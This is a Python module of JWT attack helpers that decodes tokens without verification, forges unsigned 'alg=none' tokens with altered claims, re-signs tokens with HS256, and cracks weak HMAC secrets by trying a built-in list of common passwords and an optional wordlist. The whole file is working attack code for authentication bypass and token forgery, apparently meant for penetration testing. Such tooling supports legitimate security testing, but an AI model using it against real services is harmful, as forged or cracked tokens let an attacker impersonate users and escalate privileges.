#!/usr/bin/env python3
"""
JWT analysis and tampering helpers (stdlib + optional pyjwt).

- decode without verification
- alg=none forgery
- HS256 signing / weak-secret cracking against a wordlist
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

DEFAULT_SECRETS = [
    "secret", "password", "123456", "admin", "jwt", "changeme", "key",
    "supersecret", "jwtsecret", "your-256-bit-secret", "qwerty", "letmein",
]


def _b64url_decode(part: str) -> bytes:
    pad = "=" * (-len(part) % 4)
    return base64.urlsafe_b64decode(part + pad)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def decode(token: str) -> Tuple[Dict[str, Any], Dict[str, Any]]:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT")
    header = json.loads(_b64url_decode(parts[0]))
    payload = json.loads(_b64url_decode(parts[1]))
    return header, payload


def forge_none(token: str, payload_patch: Optional[Dict[str, Any]] = None) -> str:
    header, payload = decode(token)
    header = {"alg": "none", "typ": header.get("typ", "JWT")}
    if payload_patch:
        payload.update(payload_patch)
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def sign_hs256(token: str, secret: str, payload_patch: Optional[Dict[str, Any]] = None) -> str:
    header, payload = decode(token)
    header = {"alg": "HS256", "typ": header.get("typ", "JWT")}
    if payload_patch:
        payload.update(payload_patch)
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def verify_hs256(token: str, secret: str) -> bool:
    parts = token.split(".")
    if len(parts) != 3:
        return False
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    expected = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    try:
        given = _b64url_decode(parts[2])
    except Exception:
        return False
    return hmac.compare_digest(expected, given)


def crack(token: str, wordlist_path: Optional[str] = None, extra: Optional[List[str]] = None) -> Optional[str]:
    words = list(DEFAULT_SECRETS)
    if wordlist_path:
        if not Path(wordlist_path).exists():
            raise FileNotFoundError(f"JWT wordlist not found: {wordlist_path} (refusing to silently try defaults only)")
        words += [w.strip() for w in Path(wordlist_path).read_text(errors="replace").splitlines() if w.strip()]
    if extra:
        words = extra + words
    seen = set()
    for w in words:
        if w in seen:
            continue
        seen.add(w)
        try:
            if verify_hs256(token, w):
                return w
        except Exception:
            continue
    return None
